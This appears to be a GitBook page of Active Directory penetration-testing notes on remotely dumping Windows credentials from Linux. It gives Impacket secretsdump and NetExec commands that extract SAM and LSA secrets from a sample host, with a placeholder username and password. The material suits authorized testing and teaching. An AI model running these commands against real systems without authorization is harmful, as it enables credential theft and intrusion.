---
description: >-
  Active Directory security notes for Extracting from Linux, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Extracting from Linux

### With Impacket

If you have valid credentials with the necessary rights, you can use:

```bash
secretsdump.py user1:Password@172.16.0.10
```

This command attempts to extract the secrets accessible on the remote machine.

<figure><img src="../../.gitbook/assets/image (3303).png" alt=""><figcaption></figcaption></figure>

### With NetExec / CrackMapExec

Depending on the tool used, the command can be executed with `nxc`.

Extraction SAM :

```bash
nxc smb 172.16.0.10 -u user1 -p 'Password' --sam
```

<figure><img src="../../.gitbook/assets/image (3304).png" alt=""><figcaption></figcaption></figure>

Extraction LSA :

```bash
nxc smb 172.16.0.10 -u user1 -p 'Password' --lsa
```

These commands require appropriate permissions on the target machine.

<figure><img src="../../.gitbook/assets/image (3305).png" alt=""><figcaption></figcaption></figure>
